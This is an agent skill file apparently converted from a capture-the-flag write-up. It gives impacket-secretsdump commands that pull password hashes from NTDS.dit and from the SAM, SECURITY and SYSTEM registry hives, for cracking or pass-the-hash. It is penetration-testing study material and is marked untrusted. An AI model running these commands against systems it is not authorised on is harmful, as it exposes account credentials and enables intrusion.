---
id: challenge-dumping-windows-password-hashes-d6c5a8
name: dumping windows password hashes
description: After dumping, we can crack them to reveal passwords or use them with Pass-The-Hash.
category: pwn
triggers: [dumping windows password hashes, general, unknown, dumping, windows, password, hashes]
tools: [file]
artifacts: []
requires: [attachment]
auto: false
trusted: false
priority: 30
network: false
validation: imported
source_playbook: jesusgavancho-exploit-notes-66ecc3dbe96f
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
optional_tools: [impacket]
---
# dumping windows password hashes

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-66ecc3dbe96f.json` (`TECH-2153DEC6E08B3328`)
**Source validation:** `imported`

## When to use

- dumping windows password hashes
- general
- Unknown

## Steps

### 1. Using NTDS file or Hives

After dumping, we can crack them to reveal passwords or use them with Pass-The-Hash.

```bash
# -ntds: NTDS.DIT file to parse
# -system: SYSTEM hive to parse
impacket-secretsdump -ntds ntds.dit -system system LOCAL

# -sam: SAM hive to parse
# -security: SECURITY hive to parse
# -system: SYSTEM hive to parse
impacket-secretsdump -sam sam.bak -security security.bak -system system.bak LOCAL
```

**Expected:** reveal passwords or use them with Pass-The-Hash.

## Placeholders to review

`NTDS`, `DIT`, `SYSTEM`, `SAM`, `SECURITY`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
